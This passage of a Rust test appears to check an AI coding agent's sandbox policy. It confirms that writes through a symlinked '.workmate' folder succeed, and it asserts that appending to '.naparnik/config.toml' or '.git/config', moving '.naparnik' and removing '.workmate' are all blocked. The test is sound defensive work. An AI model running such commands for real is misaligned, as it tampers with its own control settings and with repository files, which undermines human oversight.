    fs::create_dir(f.project.join("shared")).unwrap();
    std::os::unix::fs::symlink("shared", f.project.join(".workmate")).unwrap();
    let p = policy(&f, false);
    let r = sh(&backend, &p, "echo ok > .workmate/WORKMATE.md");
    assert!(r.ok, "{}", r.output);
    for script in [
        "echo x >> .naparnik/config.toml",
        "mv .naparnik moved",
        "rm .workmate",
        "echo x >> .git/config",
    ] {
        assert!(!sh(&backend, &p, script).ok, "{script}");
    }
    assert_eq!(
        fs::read_to_string(f.project.join(".naparnik/config.toml")).unwrap(),
        "# kept"
    );
}
